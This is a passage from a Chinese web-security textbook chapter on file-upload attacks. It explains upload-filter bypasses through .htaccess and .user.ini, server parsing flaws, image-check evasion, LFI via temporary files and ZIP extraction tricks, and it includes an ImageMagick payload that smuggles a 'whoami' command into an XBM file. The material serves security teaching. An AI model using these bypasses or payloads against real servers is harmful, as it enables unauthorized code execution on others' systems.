“.htaccess”是 Apache 分布式配置文件的默认名称。你也可以通过 Apache 主配置文件中的`AccessFileName`指令来修改分布式配置文件的名称。在 Apache 主配置文件中，通过`AllowOverride`指令配置“.htaccess”文件中哪些指令可以覆盖主配置文件。在低于 2.3.8 的版本中，`AllowOverride`指令默认为“All”，在 2.3.9 及更高版本中默认为“None”，即在高版本的 Apache 中，“.htaccess”默认无效。然而，即使`AllowOverride`为“All”，为了避免安全问题，它也不能覆盖主配置文件中的所有指令。关于可以覆盖的具体指令，请参考：[`httpd.apache.org/docs/2.2/mod/directive-dict.html#Context`](http://httpd.apache.org/docs/2.2/mod/directive-dict.html#Context)。当版本低于 2.3.8 时，由于默认的`AllowOverride`为“All”，你可以尝试上传“.htaccess”文件来修改部分配置，并使用`SetHandler`让 PHP 解析指定文件，如图 2.109 所示。

![](img/506531_1_En_2_Fig109_HTML.png)

图 2.109

.htaccess 的内容

首先，上传“.htaccess”文件并配置`Files`指令，使 PHP 解析“yu.txt”文件，如图 2.110 所示。

![](img/506531_1_En_2_Fig110_HTML.png)

图 2.110

结果

其次，将“yu.txt”文件上传到当前目录，此时“yu.txt”已被解析为 PHP 文件。

除了上述的`SetHandler application/x-httpd-php`，还有以下使用方式：

```
AddHandler php5-script .php
##### "AddHandler"指令的作用是建立文件扩展名与特定处理器之间的映射
##### 指定扩展名为"a.php"的文件应由"php5-srcipt"处理器处理
```

具体用法与上述相同，此处不再赘述。

2.  上传“.user.ini”绕过黑名单

自 PHP 5.3.0 起，支持基于每个目录的.htaccess 风格 INI 文件。此类文件仅由“CGI/FastCGI SAPI”处理，默认文件名为“.user.ini”。当然，你也可以使用主配置文件中的`user_ini.filename`指令来修改文件名。

当 PHP 文件执行时，除了加载“php.ini”外，还会从 PHP 文件执行的目录开始，向上扫描到 Web 根目录中的每个目录的 INI 文件。

同样，为了确保安全，“php.ini”中的所有配置都不能在“.user.ini”文件中被覆盖。PHP 中的每个配置都有自己的模式，指定该配置可以在哪里被修改，如图 2.111 所示。

![](img/506531_1_En_2_Fig111_HTML.png)

图 2.111

PHP 中的配置

根据官方手册，配置有 4 种模式，`PHP_INI_PREDIR`模式只能在“php.ini”、“.htaccess”、“httpd.conf”中配置，但实际上，`PHP_INI_PREDIR`模式的配置也可以在“.user.ini”中配置。还有一种“仅限 php.ini”的模式，`disable_functions`就是“仅限 php.ini”模式，详细的配置模式可以从官方手册查看：[`www.php.net/manual/zh/ini.list.php`](https://www.php.net/manual/zh/ini.list.php)。

`PHP_INI_PERDIR`模式中有两个特殊配置：`auto_append_file`和`auto_prepend_file`。`auto_prepend_file`的作用是指定一个在主文件解析之前被解析的文件，`auto_append_file`的作用是指定一个在主文件解析之后被解析的文件，如图 2.112 所示。

![](img/506531_1_En_2_Fig112_HTML.png)

图 2.112

auto_append_file 的代码

在实际使用中，通常使用`auto_prepend_file`。获取`auto_prepend_file`和`auto_append_file`的配置信息后，如果`prepend_file_p`不为 NULL，则调用`zend_execute_scripts`解析`prepend_file_p`，然后调用`zend_execute_scripts`解析`primary_file`和`append_file_p`。

由于`append_file_p`最后执行，如果在解析`primary_file`的操作码时发生“致命错误”或“exit”，`append_file_p`将不再被`zend_execute_scripts`解析。

然而，使用“.user.ini”文件绕过上传黑名单有很大的局限性。从上文可以看出，只有当当前目录中有 PHP 文件执行时，才会加载当前目录中的“.user.ini”文件，而上传目录中通常没有 PHP 文件，绕过方式如图 2.113 所示。

![](img/506531_1_En_2_Fig113_HTML.png)

图 2.113

.user.ini 的内容



首先，上传配置文件，并在解析主文件之前配置要解析的`yu.txt`文件。如图 2.114 所示，上传`yu.txt`文件并访问当前目录中的任意 PHP 文件。如图 2.115 所示，在解析`upload.php`文件之前，先解析`yu.txt`文件，并成功触发`phpinfo()`。

![](img/506531_1_En_2_Fig114_HTML.png)

图 2.114

`yu.txt`的内容

![](img/506531_1_En_2_Fig115_HTML.png)

图 2.115

`phpinfo`

### 2.4.4 文件后缀白名单验证绕过

白名单验证文件后缀比黑名单验证更安全、更常见。要绕过白名单，通常需要借助 Web 服务器或`ImageMagick`等组件的各种解析漏洞。

#### 2.4.4.1 Web 服务器解析漏洞

1.  IIS 解析漏洞

IIS 6 存在两个解析漏洞：`*.asp`文件夹中的所有文件都将被解析为脚本文件，名为`yu.asp;a.jpg`的文件将被解析为 ASP 文件，并且上传的`x.asp,a.jpg`文件获得的后缀是`jpg`，这可以通过白名单的验证。

2.  Nginx 解析漏洞

Nginx 的解析漏洞是由配置不当引起的问题。在 Nginx 中未配置`try_files`且 FPM 中未设置`security.limit_extensions`的场景下，可能会发生解析漏洞。Nginx 的配置如下：

```
location ~ \.php$ {
    # try_files $uri =404;
    fastcgi_pass unix:/Applications/MAMP/Library/logs/fastcgi/nginxFastCGI_php5.3.14.sock;
    fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
    include /Applications/MAMP/conf/nginx/fastcgi_params;
}
```

首先，上传`x.jpg`文件，然后访问`x.jpg/1.php`。`location`值以`.php`结尾，将被移交给 FPM 处理。此时，`$fastcgi_script_name`的值为`x.jpg/1.php`；当 PHP 中设置了`cgi.fix_pathinfo`配置时，`x.jpg/1.php`文件不存在，开始回退以移除最右边的`/`及其后内容。然后继续检查`x.jpg`是否存在；如果此时`x.jpg`存在，该文件将被当作 PHP 处理。如果 FPM 未设置`security.limit_extensions`来限制执行的文件后缀为`php`，则会发生解析漏洞，如图 2.116 所示。

![](img/506531_1_En_2_Fig116_HTML.png)

图 2.116

结果

#### 2.4.4.2 APACHE 解析漏洞

1.  多后缀文件解析漏洞

在 Apache 中，单个文件支持多个后缀。如果多个后缀有对应的`handler`或`media-types`，则对应的`handler`将处理当前文件。在`AddHandler application/x-httpd-php .php`配置下，`x.php.xxx`文件将使用`application/x-httpd-php`来处理当前文件，如图 2.117 所示。

![](img/506531_1_En_2_Fig117_HTML.png)

图 2.117

`phpinfo`

```
AddType application/x-httpd-php .php
##### TypesConfig points to the file containing the list of mappings from
##### filename extension to MIME-type.
#TypesConfig /Applications/MAMP/conf/apache/mime.types
```

上述 Apache 配置，当使用`AddType`（而非之前的`AddHandler`）时，具有多个后缀的文件将从最右边的后缀开始识别。如果该后缀没有对应的 MIME 类型或 Handler，则会继续向左检查后缀，直到该后缀具有对应的 MIME 类型或 Handler。因为`x.php.xxx`文件的`xxx`后缀没有对应的 handler 或 mime 类型，所以向左检查 PHP 后缀，该文件将被移交给`application/x-httpd-php`处理，如图 2.118 所示。如果白名单中存在罕见的后缀，可以尝试此方法。

2.  Apache CVE-2017-15715

访问[`​cve.​mitre.​org/​cgi-bin/​cvename.​cgi?​name=​CVE-2017-15715`](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-15715)。根据 CVE 的描述，可以看出在 HTTPD 2.4.0 到 2.4.29 版本中，`FilesMatch`指令中的正则模式中的`$`可以匹配换行符，这可能导致黑名单被绕过。

![](img/506531_1_En_2_Fig118_HTML.png)

图 2.118

结果

```
<FilesMatch \.php$>
SetHandler application/x-httpd-php
</FilesMatch>
```

上述 Apache 配置的初衷是只解析以`.php`结尾的文件，但由于 CVE-2017-15715 漏洞，以`.php\n`结尾的文件也可以被解析，那么你可以上传`x.php\n`文件来绕过黑名单。然而，在通过`PHP $_FILES`上传的过程中，`$_FILES['name']`会清除`\n`字符，因此无法利用。下面使用`file_put_contents`来实现上传代码。测试代码如图 2.119 所示。

![](img/506531_1_En_2_Fig119_HTML.png)

图 2.119

PHP 代码

在上述代码中，上传 PHP 文件失败，如图 2.120 所示。

![](img/506531_1_En_2_Fig120_HTML.png)

图 2.120

结果

上传`x.php\n`文件成功，如图 2.121 所示。

![](img/506531_1_En_2_Fig121_HTML.png)

图 2.121

结果

### 2.4.5 文件访问禁止绕过

在测试中，经常会遇到允许任意上传的功能。但发现上传的脚本文件无法被解析或访问。通常，上传目录中的脚本文件在 Web 服务器中被配置为禁止访问。当上传目录中的文件无法访问时，最好的绕过方法肯定是将文件上传到根目录，例如尝试上传类似`../x.php`的文件。然而，这种方法对于`$_FILES`无法实现，因为 PHP 在注册`$_FILES['name']`时调用`_basename()`方法来处理文件名，如图 2.122 和 2.123 所示。

![](img/506531_1_En_2_Fig122_HTML.png)

图 2.122

`_basename()`的代码

![](img/506531_1_En_2_Fig123_HTML.png)

图 2.123

`_basename()`的代码

`_basename`方法将获取`/`或`\`之后的最后一个字符，因此上传`../x.php`文件无法实现目录遍历。因为在`_basename`函数之后，`$_FILES['name']`的值是`x.php`。

#### 2.4.5.1 .htaccess 禁止脚本文件执行绕过

在低于 9.22 版本的 jQuery-File-Upload 自带的上传脚本（`server/php/index.php`）中，用于验证上传文件后缀的正则规则是：

```
'accept_file_types' => '/.+$/i'
```



也就是说，允许上传任何文件。之所以有自信允许任意文件上传，是因为其上传目录中存在自己的`.htaccess`文件，该文件配置了上传的脚本文件无法被执行。

```
SetHandler default-handler
ForceType application/octet-stream
Header set Content-Disposition attachment
##### The following unsets the forced type and Content-Disposition headers
##### for known image files:
<FilesMatch "(?i)\.(gif|jpe?g|png)$">
ForceType none
Header unset Content-Disposition
</FilesMatch>
##### The following directive prevents browsers from MIME-sniffing the content-type.
##### This is an important complement to the ForceType directive above:
Header set X-Content-Type-Options nosniff
##### Uncomment the following lines to prevent unauthorized download of files:
#AuthName "Authorization required"
#AuthType Basic
#require valid-user
```

然而，从 Apache 2.3.9 开始，`AllowOverride`默认为`None`，因此`.htaccess`中的任何指令都无法使用。`SetHandler`和`ForceType`指令也变得无效。直接上传 PHP 文件将会被执行。后续官方将正则修改为`'accept_file_types' => '/\.(gif|jpe?g|png)$/i'`。

#### 2.4.5.2 上传文件到 OSS

随着云对象存储的发展，越来越多的网站选择将文件上传到 OSS。当然，上传到 OSS 的脚本文件不会被服务器解析，因此许多开发者在将文件上传到 OSS 时会允许任意文件上传。虽然服务器不解析脚本文件，但你可以上传 HTML、SVG 等文件供浏览器解析，从而实现 XSS。然而，在`[aliyuncs.com](http://aliyuncs.com)`域名下，XSS 没什么用处。

但现在 OSS 提供了绑定域名的功能，如图 2.124 所示。许多网站会将 OSS 绑定到自己的二级域名。此时，上传 HTML 文件导致的 XSS 就可以被利用了，此处不再详细描述。

![Fig. 2.124 OSS 绑定域名](img/506531_1_En_2_Fig124_HTML.png)

#### 2.4.5.3 使用文件包含绕过

在 PHP 文件包含中，程序通常会将包含的文件后缀限制为`.php`或其他特定后缀，如图 2.125 所示。如今，`00`截断越来越少见。如果上传目录中的脚本文件无法被访问或解析，如图 2.126 所示，那么可以上传一个 PHP 文件来匹配文件包含以实现解析，如图 2.127 所示。

![Fig. 2.125 PHP 代码](img/506531_1_En_2_Fig125_HTML.png)

![Fig. 2.126 结果](img/506531_1_En_2_Fig126_HTML.png)

![Fig. 2.127 结果](img/506531_1_En_2_Fig127_HTML.png)

在类似场景中也存在 SSTI。用户通常会选择一个可以加载的模板，但模板文件后缀通常是硬编码的，因此此时可以通过任意文件上传来上传模板文件，然后渲染上传的模板以实现 SSTI。例如：[`www.yulegeyu.com/2019/02/15/Some-vulnerabilities-in-JEECMSV9/`](http://www.yulegeyu.com/2019/02/15/Some-vulnerabilities-in-JEECMSV9/)

#### 2.4.5.4 一些可以被绕过的 Web 配置

通常，上传目录在 Web 服务器中被配置为禁止文件执行，但在配置不当时可能会被绕过。

1.  **由`pathinfo`引起的绕过**

    Nginx 的配置如下：

    ```
    location ~ /upload/.*\.(php|php5|phtml|pht)$ {
        deny all;
    }
    location ~ \.php(/|$) {
        #try_files $uri =404;
        fastcgi_pass unix:/Applications/MAMP/Library/logs/fastcgi/nginxFastCGI_php5.4.45.sock;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
        include /Applications/MAMP/conf/nginx/fastcgi_params;
    }
    ```

    由于`pathinfo`在各大框架中的普及，许多系统支持`pathinfo`，并将类似`x.php/xxxx`的路径传递给 FPM 进行分析，但`x.php/xxx`不符合`deny all`的匹配规则，导致绕过。参见图 2.128。

    ![Fig. 2.128 绕过结果](img/506531_1_En_2_Fig128_HTML.png)

2.  **由`location`匹配顺序引起的绕过**

    在 Nginx 配置中，经常出现多个`location`可以匹配请求 URI 的场景。此时，由哪个`location`语句块处理取决于`location`块的匹配优先级。Nginx 配置如下：

    ```
    location /book/upload/ {
        deny all;
    }
    location ~ \.php(/|$) {
        #try_files $uri =404;
        fastcgi_pass unix:/Applications/MAMP/Library/logs/fastcgi/nginxFastCGI_php5.4.45.sock;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
        include /Applications/MAMP/conf/nginx/fastcgi_params;
    }
    ```

    `location`块的匹配优先级是先匹配普通`location`，再匹配正则`location`。如果有多个普通`location`匹配 URI，则根据最长前缀原则选择`location`。普通`location`匹配完成后，如果不是完全匹配，则不会结束，而是继续交给正则`location`检测。如果正则匹配成功，则普通`location`匹配的结果将被覆盖。因此，在上述配置中，`deny all`被正则`location`覆盖，上传目录中的 PHP 文件仍然可以正常执行，如图 2.129 所示。

    ![Fig. 2.129 结果](img/506531_1_En_2_Fig129_HTML.png)

    正确的配置方法应该在普通匹配前添加`^~`，这意味着只要普通匹配成功，即使不是完全匹配，也不会进行正则匹配。因此，在此配置下可以成功禁止 PHP 文件的解析，如图 2.130 所示。

    ```
    location ^~ /book/upload/ {
        deny all;
    }
    ```

    ![Fig. 2.130 结果](img/506531_1_En_2_Fig130_HTML.png)

    以上配置与普通匹配不同，只要正则`location`匹配成功，就不会考虑后续的`location`块。正则`location`的匹配顺序与配置文件中的物理顺序有关，物理顺序靠前的会先被匹配。因此，在上述配置中，两个匹配都是正则匹配，那么上传目录中的 PHP 文件仍将根据匹配顺序交给 FPM 进行分析，如图 2.131 所示。

    ```
    location ~ \.php$ {
        #try_files $uri =404;
        fastcgi_pass unix:/Applications/MAMP/Library/logs/fastcgi/nginxFastCGI_php5.4.45.sock;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
        include /Applications/MAMP/conf/nginx/fastcgi_params;
    }
    location ~ /book/upload/ {
        deny all;
    }
    ```

    ![Fig. 2.131 结果](img/506531_1_En_2_Fig131_HTML.png)

3.  **利用 Apache 解析漏洞绕过**




`<Directory "/Applications/MAMP/htdocs/book/upload/"><FilesMatch ".(php|php5|phtml)$">Deny from all</FilesMatch></Directory>` Apache 通常使用上述配置来禁止访问上传目录中的脚本文件。此时，可以利用 Apache 的解析漏洞上传“`yu.php.aaa`”文件，使其不符合“deny all”匹配规则而被绕过，如图 2.132 所示。

![](img/506531_1_En_2_Fig132_HTML.png)

图 2.132

结果

### 2.4.6 绕过图片检查以实现代码执行

一些开发者认为，如果上传的文件是正常图片，则不可能执行代码，因此允许上传任何后缀的文件。但在 PHP 中，检测文件是否为正常图片的方法通常可以被绕过。

1.  `getimagesize` 绕过

`getimagesize` 函数用于计算任何图像文件的大小，并返回图像的大小和文件类型。如果文件不是有效的图像文件，它将返回`FALSE`并抛出`E_WARNING`错误，如图 2.133 所示。

![](img/506531_1_En_2_Fig133_HTML.png)

图 2.133

PHP 代码

直接上传 PHP 文件的尝试会失败，如图 2.134 所示。

![](img/506531_1_En_2_Fig134_HTML.png)

图 2.134

jpg 的内容

绕过`getimagesize`相对容易，只要将 PHP 代码添加到图像内容中，就可以成功绕过，如图 2.135 所示。此时，上传的 PHP 文件可以被正常解析，如图 2.136 所示。

![](img/506531_1_En_2_Fig135_HTML.png)

图 2.135

绕过

![](img/506531_1_En_2_Fig136_HTML.png)

图 2.136

结果

同时，`getimagesize`对 XBM 格式图片的计算——一种纯文本图片格式。`getimagesize`在计算 XBM 时会逐行读取 XBM 文件。如果某一行匹配`#define %s %d`，则会使用`sscanf`函数来获取字符串和数字。如果最终的`height`和`width`不为 NULL，那么`getimagesize`将成功返回。因为是逐行读取，所以`height`和`width`可以放在任何一行。

```c
while ((fline=php_stream_gets(stream, NULL, 0)) != NULL) {
    if (sscanf(fline, "#define %s %d", iname, &value) == 2) {
        if (!(type = strrchr(iname, '_'))) {
            type = iname;
        } else {
            type++;
        }
        if (!strcmp("width", type)) {
            width = (unsigned int) value;
        }
        if (!strcmp("height", type)) {
            height = (unsigned int) value;
        }
        if (width && height) {
            return IMAGE_FILETYPE_XBM;
        }
    }
}
```

使用 XBM 通过`getimagesize`检查并同时利用`imagemagick`。

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|whoami ")'
pop graphic-context
#define height 100
#define width 1100
```

2.  `imagecreatefromjpeg` 绕过

`imagecreatefromjpeg`方法会将图像渲染以生成新图像。注入到图像中的脚本代码在渲染后会消失。但针对此方法也有成熟的绕过脚本：[`​github.​com/​BlackFan/​jpg_​payload`](https://github.com/BlackFan/jpg_payload)。测试代码如图 2.137 所示。

![](img/506531_1_En_2_Fig137_HTML.png)

图 2.137

PHP 代码

首先上传正常的图像文件，然后下载渲染后的图像，运行`jpg_payload.php`处理下载的图像，将代码注入到图像文件中，再上传新生成的图像。可以看到，`imagecreatefromjpeg`后注入的脚本代码仍然存在，参见图 2.138。

![](img/506531_1_En_2_Fig138_HTML.png)

图 2.138

执行过程

### 2.4.7 利用上传生成的临时文件进行攻击

PHP 在文件上传过程中会生成临时文件，并在上传后删除临时文件。当存在本地文件包含漏洞但找不到上传功能且没有可包含的文件时，可以尝试包含上传生成的临时文件来配合攻击。

1.  通过 phpinfo 进行 LFI

由于临时文件的文件名中有 6 个随机字符，并且文件在上传完成后会被删除，在有限的时间内找到临时文件名是一个大问题。然而，当前环境中的所有变量都会在`phpinfo`函数中输出。如果存在`$_FILES`变量，它也会被输出，因此如果目标存在`phpinfo`函数的文件，上传一个文件到`phpinfo`，就可以轻松获取`tmp_name`，如图 2.139 所示。对于 LFI 结合 phpinfo 的场景有成熟的脚本，此处不详细描述。

![](img/506531_1_En_2_Fig139_HTML.png)

图 2.139

PHPinfo

2.  通过 Upload_Progress 进行 LFI

当`session.upload_progress.enabled`选项启用时，PHP 可以在每个文件上传时监控上传进度。从 PHP 5.4 开始，此配置可用且默认启用。上传文件时，POST 变量中存在一个与 INI 中设置的`session.upload_progress.name`同名的变量。当 PHP 检测到这样的 POST 请求时，它会向`Session`添加一组数据，写入上传进度等信息，其索引是`session.upload_progress.prefix`的值和`$_POST[session.upload_progress.name]`拼接而成。`session.upload_progress.prefix`默认值是`upload_progress_`，`session.upload_progress.name`默认值是`php_session_upload_progress`。因此，上传时需要 POST `php_session_upload_progress`。此时，上传的文件名将被写入`SESSION`，而`PHPSESSION`默认保存为文件，可用于 LFI，如图 2.140 所示。

![](img/506531_1_En_2_Fig140_HTML.png)

图 2.140

执行过程

由于`session.upload_progress.cleanup`默认配置为 ON，即`upload_progress`添加的`Session`在读取 POST 数据后会被清除。因此，需要在 Session 文件被清除之前使用条件竞争来包含 Session 文件，然后执行代码。条件竞争的结果如图 2.141 所示。

![](img/506531_1_En_2_Fig141_HTML.png)

图 2.141

结果

3.  通过段错误进行 LFI




段错误方法通过向发生段错误异常的 URL 上传文件来实现，这会导致在垃圾回收之前异常退出，而上传生成的临时文件将不会被删除。最后，通过同时上传大量文件并枚举临时文件名的所有可能性，LFI 漏洞利用成功，如图 2.140 所示。在 PHP 7 中，如果用户可以控制`file`函数的参数，则可以抛出段错误。至于“段错误”形成的原因，你可以直接参考 Nu1L 团队成员 wupco 的分析：[`hackmd.io/s/Hk-2nUb3Q`](https://hackmd.io/s/Hk-2nUb3Q)。

### 2.4.8 使用 `file_put_contents` 上传文件

除了使用“FILES”上传外，在测试中还会遇到另一种上传格式。这种方法是在获取文件内容后使用`file_put_contents`来保存文件，如图 2.142 所示。

![](img/506531_1_En_2_Fig142_HTML.png)

图 2.142

执行过程

1.  `file_put_contents` 上传文件黑名单绕过

在文件名可控的场景下，即使开发者没有在“FILES”上传中过滤“/../”字符，PHP 在注册`FILES['name']`变量时也会使用`_basename`函数进行处理，因此用户无法输入“/../”等字符。而在`file_put_contents`函数中，文件路径参数可能是一个绝对路径，因此 PHP 肯定不会使用`basename`函数来处理此参数。当文件名可控时，`file_put_contents`上传可以实现目录遍历。

当图 2.143 所示的代码出现在 Nginx+PHP 服务器中，并且“upload”目录中没有可执行文件时，你需要寻找其他方法来绕过黑名单。当`file_put_contents`的第一个参数是`yu.php/.`时，可以正常写入`yu.php`文件，并且代码获取的后缀是空字符串，因此可以绕过黑名单，如图 2.144 所示。

![](img/506531_1_En_2_Fig143_HTML.png)

图 2.143

PHP 代码

![](img/506531_1_En_2_Fig144_HTML.png)

图 2.144

执行过程

使用`file_put_contents`时，会在`zend_virtual_cwd.c`的`virtual_file_ex`方法中调用`tsrm_realpath_r`方法来标准化路径。`file_put_contents`方法的部分调用栈如下。

```
virtual_file_ex zend_virtual_cwd.c:1390
expand_filepath_with_mode fopen_wrappers.c:820
expand_filepath_ex fopen_wrappers.c:758
expand_filepath fopen_wrappers.c:750
_php_stream_fopen plain_wrapper.c:994
php_plain_files_stream_opener plain_wrapper.c:1080
_php_stream_open_wrapper_ex streams.c:2055
zif_file_put_contents file.c:610
```

在`tsrm_realpath_r`方法中添加以下代码：

```c
while (1) {
    if (len <= start) {
        if (link_is_dir) {
            *link_is_dir = 1;
        }
        return start;
    }
    i = len;
    while (i > start && !IS_SLASH(path[i-1])) {
        i--;
    }
    if (i == len || (i == len - 1 && path[i] == '.')) {
        /* remove double slashes and '.' */
        len = i - 1;
        is_dir = 1;
        continue;
    }
    else if (i == len - 2 && path[i] == '.' && path[i+1] == '.') {
        /* remove '..' and previous directory */
        is_dir = 1;
        if (link_is_dir) {
            *link_is_dir = 1;
        }
        ...
    }
    path[len] = 0;
}
```

在此方法中，如果路径以“/.”结尾，`len`将被定义为“/”字符的索引，然后执行：

```c
path[len] = 0;
```

截断“/.”字符并将其处理为正常路径。然而，此方法只能创建新文件，覆盖现有文件时会抛出错误，如图 2.145 所示。

![](img/506531_1_En_2_Fig145_HTML.png)

图 2.145

执行过程

类似地，`tsrm_realpath_r`方法中存在以下代码：

```c
save = (use_realpath != CWD_EXPAND);
...
if (save && php_sys_lstat(path, &st) < 0) {
    if (use_realpath == CWD_REALPATH) { /* file not found */
        return -1;
    }
    /* continue resolution anyway but don't save result in the cache */
    save = 0;
}
```

`php_sys_lstat`是`lstat`方法的宏定义。`lstat`方法用于获取文件信息。如果执行失败，返回-1；如果执行成功，返回 0。因此，当文件不存在时，`lstat`返回-1，进入`if`语句块，`save`变量被重置为 0。当文件存在时，`lstat`返回 0，不进入`if`语句块，`save`变量仍为 1。

当`save`变量为 1 时，进入以下语句块：

```c
if (save) {
    directory = S_ISDIR(st.st_mode);
    if (link_is_dir) {
        *link_is_dir = directory;
    }
    if (is_dir && !directory) { /* not a directory */
        free_alloca(tmp, use_heap);
        return -1;
    }
}
```

在判断路径以“/.”结尾后，`is_dir`被赋值为 1。然而，在截断“/.”字符后，`lstat`获取的路径信息不再是目录而是文件。即`directory`为 0。如果`is_dir`和`directory`不同，则返回-1。

```c
path_length = tsrm_realpath_r(resolved_path, start, path_length, &ll, &t, use_realpath, 0, NULL);
if (path_length < 0) {
    errno = ENOENT;
    return 1;
}
```

当返回值为-1 时，定义错误号，最终导致文件写入失败。

2.  “DIE”绕过

许多网站将日志或缓存直接写入 PHP 文件。为了防止日志或缓存文件执行代码，他们会在文件开头添加`<?php exit();?>`。在图 2.146 所示的代码中，用户可以完全控制文件名，包括协议。

![](img/506531_1_En_2_Fig146_HTML.png)

图 2.146

PHP 代码

在官方手册（[`www.php.net/manual/zh/filters.string.php`](https://www.php.net/manual/zh/filters.string.php)）中，可以找到有许多过滤器，因此这里可以使用一些字符串过滤器来处理`exit()`，以便后续编写的代码可以被执行，并且可以使用`base64_decode`进行处理。

```c
PHPAPI zend_string *php_base64_decode_ex(const unsigned char *str, size_t length, zend_bool strict) { /* {{{ */
    const unsigned char *current = str;
    int ch, i = 0, j = 0, padding = 0;
    zend_string *result;

    result = zend_string_alloc(length, 0);

    while (length-- > 0) { /* run through the whole string, converting as we go */
        ch = *current++;
        if (ch == base64_pad) {
            padding++;
            continue;
        }
        ch = base64_reverse_table[ch];
        if (!strict) { /* skip unknown characters and whitespace */
            if (ch < 0) {
                continue;
            }
        }
        ...
```

PHP 的`base64_decode`方法默认为非严格模式。除了跳过填充字符“=”外，如果存在使`base64_reverse_table[ch]<0`的字符，也会被跳过。




`static const short base64_reverse_table[256] = {-2, -2, -2, -2, -2, -2, -2, -2, -2, -1, -1, -2, -2, -1, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-1, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, 62, -2, -2, -2, 63,52, 53, 54, 55, 56, 57, 58, 59, 60, 61, -2, -2, -2, -2, -2, -2,-2, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14,15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, -2, -2, -2, -2, -2,-2, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40,41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2,-2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2, -2};`

可以从`base64_reverse_table`中发现，只有当字符的 ASCII 值为 43、47-57、65-90、97-122 时，`base64_reverse_table[ch]>=0`才为真，对应的字符是`+, /, 0-9, a~z, A~Z`，其余字符将被跳过。`<?php exit();?>\n`会移除被跳过的字符，剩下的`phpexit`。在 base64 解码中，它是一组 4 字节的数据，因此需要填充 1 字节。最终解码后，乱码后面的代码可以正常执行，如图 2.147 所示。

![](img/506531_1_En_2_Fig147_HTML.png)

图 2.147

执行过程

### 2.4.9 ZIP 文件上传导致的上传问题

为了实现批量上传，许多系统支持上传 ZIP 压缩包，然后在后端解压 ZIP 文件。如果解压后的文件处理不当，会导致安全问题。过去，PHPCMS 就曾因未处理上传的 ZIP 文件而出现安全问题。

1.  1.

    未处理解压后的文件

图 2.148 中的代码在上传时仅限制文件后缀为 zip，但对解压后的文件未做任何处理。因此，将 PHP 文件压缩成 ZIP 文件，然后上传该 ZIP 文件，后端解压即可实现任意文件上传，如图 2.149 所示。

![](img/506531_1_En_2_Fig148_HTML.png)

图 2.148

PHP 代码

![](img/506531_1_En_2_Fig149_HTML.png)

图 2.149

执行过程

1.  2.

    未递归检测上传目录导致绕过

为了解决解压文件导致的安全问题，许多程序会在 ZIP 解压后检测上传目录中是否存在脚本文件，如果存在则删除。例如，图 2.150 中的代码，在解压完成后，会通过`readdir`获取上传目录中的所有文件和目录。如果发现后缀不是`jpg, gif, or png`的文件，就会将其删除。但上述代码只检测了上传目录，没有递归检测上传目录下的所有目录。因此，如果解压出一个目录，目录中的文件就不会被检测到。虽然`hello`目录的后缀不在白名单中，但`unlink`一个目录不会成功，只会抛出一个警告。因此，目录和目录中的文件都被保留了下来，如图 2.151 所示。

![](img/506531_1_En_2_Fig150_HTML.png)

图 2.150

PHP 代码

![](img/506531_1_En_2_Fig151_HTML.png)

图 2.151

执行过程

当然，也可以在压缩包中创建一个名为`x.jpg`的新目录，这样可以直接绕过`unlink`，甚至不会抛出警告，如图 2.152 所示。

![](img/506531_1_En_2_Fig152_HTML.png)

图 2.152

执行过程

1.  3.

    条件竞争导致绕过

在图 2.153 所示的代码中，会递归检测上传目录下的所有目录，因此之前的绕过方法不再有效。

![](img/506531_1_En_2_Fig153_HTML.png)

图 2.153

PHP 代码

在这种情况下，可以通过条件竞争的方式绕过，即在文件被删除之前访问该文件，并在非上传目录生成另一个脚本文件，如图 2.154 和 2.155 所示。

![](img/506531_1_En_2_Fig154_HTML.png)

图 2.154

执行过程

![](img/506531_1_En_2_Fig155_HTML.png)

图 2.155

结果

通过不断上传文件和访问文件，在文件被删除之前访问到文件，最终将脚本文件生成到其他目录以实现绕过，如图 2.156 所示。

![](img/506531_1_En_2_Fig156_HTML.png)

图 2.156

结果

1.  4.

    解压异常退出导致绕过

为了避免条件竞争问题，图 2.157 中的代码将文件解压到一个随机目录中。因为目录名不可预测，所以条件竞争不再可能。`ZipArchive`对象中的`extractTo`方法在解压失败时会返回 false。许多程序会在解压失败后立即退出程序，但实际上，可以构造一个解压到一半然后解压失败的 ZIP 包。使用`010 Editor`修改生成的 ZIP 包，将`2.php`后的内容修改为`0xff`，然后保存生成新的 ZIP 文件，如图 2.158 所示。

![](img/506531_1_En_2_Fig157_HTML.png)

图 2.157

PHP 代码

![](img/506531_1_En_2_Fig158_HTML.png)

图 2.158

zip 的内容

因为解压失败，在`check_dir`方法之前执行了`exit`，所以解压出的脚本文件不会被删除。然后枚举目录的所有可能性，最终运行到脚本文件，如图 2.159 所示。

![](img/506531_1_En_2_Fig159_HTML.png)

图 2.159

执行过程

1.  5.

    解压特殊文件导致绕过

为了修复异常退出导致的绕过，代码被修改为以下代码。解压失败后，将调用`check_dir`方法删除目录中的非法文件，因此此时使用异常退出方法不再有效。

```php
if($zip->extractTo($dir.$temp_dir) === false) {
    check_dir($dir);
    exit('Unzip Failed');
}
```

